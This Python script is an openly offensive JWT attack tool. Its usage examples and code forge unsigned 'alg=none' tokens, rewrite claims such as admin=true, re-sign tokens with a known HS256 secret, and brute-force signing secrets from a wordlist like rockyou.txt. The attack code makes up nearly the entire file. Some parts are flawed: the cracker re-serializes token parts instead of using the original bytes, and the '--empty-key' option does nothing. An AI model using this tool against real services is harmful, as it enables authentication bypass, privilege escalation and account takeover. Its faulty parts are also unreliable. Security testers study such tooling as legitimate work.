#!/usr/bin/env python3
"""
jwt_forge.py - JWT attacks: alg=none forging, HS256 signing, offline secret cracking.

Examples
--------
  # show header + payload
  python jwt_forge.py decode eyJhbGci...

  # strip signature, alg=none
  python jwt_forge.py none eyJhbGci... --alg none

  # same but claim it's HS256 with an empty key (some libs accept it)
  python jwt_forge.py none eyJhbGci... --alg HS256 --empty-key

  # rewrite a claim and sign with a known secret
  python jwt_forge.py sign eyJhbGci... --secret s3cr3t --set admin=true --set sub=1

  # crack an HS256 signature against a wordlist
  python jwt_forge.py brute eyJhbGci... --wordlist rockyou.txt

No third-party packages.
"""

import argparse
import base64
import hashlib
import hmac
import json
import sys

B64 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"


def b64d(s: str) -> bytes:
    s = s.strip().replace("=", "")
    pad = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)


def b64e(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def split(token: str):
    parts = token.split(".")
    if len(parts) < 2:
        sys.exit("not a JWT: expected at least header.payload")
    header = json.loads(b64d(parts[0]))
    payload = json.loads(b64d(parts[1]))
    sig = parts[2] if len(parts) > 2 else ""
    return header, payload, sig


def sign_hs256(header: dict, payload: dict, key: bytes) -> str:
    h = b64e(json.dumps(header, separators=(",", ":")).encode())
    p = b64e(json.dumps(payload, separators=(",", ":")).encode())
    msg = f"{h}.{p}".encode()
    return f"{h}.{p}." + b64e(hmac.new(key, msg, hashlib.sha256).digest())


def cmd_decode(args):
    h, p, s = split(args.token)
    print("header :", json.dumps(h, indent=2))
    print("payload:", json.dumps(p, indent=2))
    print("sig    :", s or "(none)")


def cmd_none(args):
    h, p, _ = split(args.token)
    for k in ("kid", "jku", "jwk", "x5u"):
        if not args.keep_header_extras:
            h.pop(k, None)
    h["alg"] = args.alg
    if args.typ:
        h["typ"] = args.typ
    for kv in args.set or []:
        k, _, v = kv.partition("=")
        p[k] = coerce(v)
    out = f"{b64e(json.dumps(h, separators=(',', ':')).encode())}." \
          f"{b64e(json.dumps(p, separators=(',', ':')).encode())}."
    if args.empty_key:
        out += ""  # alg HS256 with empty signature; many parsers treat it as zero-length key
    print(out)


def cmd_sign(args):
    h, p, _ = split(args.token)
    h["alg"] = args.alg
    for kv in args.set or []:
        k, _, v = kv.partition("=")
        p[k] = coerce(v)
    key = args.secret.encode()
    print(sign_hs256(h, p, key))


def cmd_brute(args):
    h, p, sig = split(args.token)
    if not sig:
        sys.exit("token has no signature to crack")
    h64 = b64e(json.dumps(h, separators=(",", ":")).encode())
    p64 = b64e(json.dumps(p, separators=(",", ":")).encode())
    msg = f"{h64}.{p64}".encode()
    target = b64d(sig)

    n = 0
    with open(args.wordlist, "rb") as f:
        for raw in f:
            cand = raw.rstrip(b"\r\n")
            if args.mutate:
                variants = {
                    cand,
                    cand.lower(),
                    cand.capitalize(),
                    cand + b"123",
                    cand + b"!",
                    cand + b"2025",
                    cand + b"2026",
                }
            else:
                variants = {cand}
            for v in variants:
                n += 1
                if hmac.compare_digest(hmac.new(v, msg, hashlib.sha256).digest(), target):
                    print(f"[+] secret = {v!r}  (tried {n})")
                    return
    print(f"[-] not found after {n} candidates")


def coerce(v: str):
    if v == "true":
        return True
    if v == "false":
        return False
    if v == "null":
        return None
    try:
        return int(v)
    except ValueError:
        try:
            return float(v)
        except ValueError:
            return v


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("decode")
    p.add_argument("token")
    p.set_defaults(func=cmd_decode)

    p = sub.add_parser("none")
    p.add_argument("token")
    p.add_argument("--alg", default="none")
    p.add_argument("--typ")
    p.add_argument("--empty-key", action="store_true")
    p.add_argument("--keep-header-extras", action="store_true")
    p.add_argument("--set", action="append", help="key=value claim override")
    p.set_defaults(func=cmd_none)

    p = sub.add_parser("sign")
    p.add_argument("token")
    p.add_argument("--secret", required=True)
    p.add_argument("--alg", default="HS256")
    p.add_argument("--set", action="append")
    p.set_defaults(func=cmd_sign)

    p = sub.add_parser("brute")
    p.add_argument("token")
    p.add_argument("--wordlist", required=True)
    p.add_argument("--mutate", action="store_true")
    p.set_defaults(func=cmd_brute)

    args = ap.parse_args()
    args.func(args)


if __name__ == "__main__":
    main()
